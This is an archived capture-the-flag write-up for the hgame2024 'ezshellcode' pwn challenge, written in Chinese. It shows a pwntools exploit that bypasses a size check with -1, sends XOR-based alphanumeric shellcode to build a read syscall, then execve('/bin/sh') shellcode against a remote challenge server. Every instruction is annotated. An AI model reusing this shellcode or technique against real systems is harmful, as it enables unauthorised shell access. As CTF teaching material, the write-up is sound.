---
title: hgame2024 week1 - ezshellcode
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/02/05/W1_ezshellcode
published_at: '2024-02-05'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- CTF
- pwn
- shellcode
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:4cf33bd964d3549e240ca222cdb9ececbff3bf97d2a7650a7394e49cf4ba9389
---

> **原文标题**：hgame2024 week1 - ezshellcode
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/02/05/W1_ezshellcode>
> **发布日期**：2024-02-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | no |

## 解题思路

看似被size限制了大小，实际上在read的时候size是uint64_t，因此输入-1可以绕过size的问题；
但是题目还限制了输入的字符，考虑用异或和pop、push来控制寄存器和syscall(0x0f05)

先观察一下寄存器：

![regs](./images/01.webp)

## EXPLOIT

```iseeu
from pwn import *
context.arch = 'amd64'
context.terminal = ['tmux','splitw','-h']

def payload(lo:int):
    global sh
    if lo:
        sh = process('./shellcode')
        if lo & 2:
            gdb.attach(sh, gdbscript='b *$rebase(0x1456)')
    else:
        sh = remote('47.100.139.115', 31258)

    sh.recvuntil(b':')
    sh.sendline(b'-1') # size is ulong
    sh.recvuntil(b':')

    # payload 1, make read syscall to input unlimited shellcode
    code = '''
    xor byte ptr [rax + 0x36], bl
    xor bl, byte ptr [rax + 0x36]
    xor bl, byte ptr [rax + 0x33]
    xor byte ptr [rax + 0x31], bl
    xor byte ptr [rax + 0x32], bl
    push rdi
    pop rax
    push rsi
    pop rdx
    '''
    shc = asm(code)
    shc += b'PX'*15 + b'KAD'
    sh.send(shc)

    # payload 2, open shell
    code = '''
    mov rbx, 0x68732f6e69622f
    push rbx
    push rsp
    pop rdi
    xor esi, esi
    xor edx, edx
    push 0x3b
    pop rax
    syscall
    '''
    shc = asm(code)
    shc = b'0'*0x33 + shc # align with the next byte to be executed
    sh.send(shc)

    sh.interactive()
```

## shellcode详解

接下来是对第一段shellcode的解释

```iseeu
xor byte ptr [rax + 0x36], bl ; 0X6
xor bl, byte ptr [rax + 0x36] ; 2X6 zero out bl
xor bl, byte ptr [rax + 0x33] ; 2X3 clone intermediate value
xor byte ptr [rax + 0x31], bl ; 0X1 make 0x0f
xor byte ptr [rax + 0x32], bl ; 0X2 make 0x05
push rdi ; W
pop rax  ; X zero out rax
push rsi ; V
pop rdx  ; Z sufficient bytes to read

push rax ; P
pop rax  ; X *15 fill up shellcode until the size reached 0x30

syscall  ; KA; will be xored to 0x0f05
?        ; D ; the intermediate value to make syscall

?        ; a byte at +0x36, will be used to store bl
```
